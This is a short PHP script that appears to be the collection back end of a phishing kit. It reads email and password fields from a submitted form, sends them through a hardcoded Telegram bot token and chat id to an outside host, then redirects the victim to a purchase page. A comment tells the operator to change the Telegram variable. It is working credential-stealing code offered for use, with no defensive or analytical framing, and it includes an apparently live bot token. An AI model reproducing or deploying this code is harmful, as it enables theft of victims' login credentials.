<?php
$message .= "email   : ".$_POST['email']."\n";
$message .= "password   : ".$_POST['password']."\n";


// IMPORTANT VARIABLE MUST BE CHANGED FOR TELEGRAM


$token = "7628274621:AAGyPfKXtwh-zl2EYdQvD7EFrac8HZ2z8lk";
    file_get_contents("https://api.telegram.org/bot$token/sendMessage?chat_id=7378155762&text=" . urlencode($message)."" );

header("Location: purchase.htm");

?>
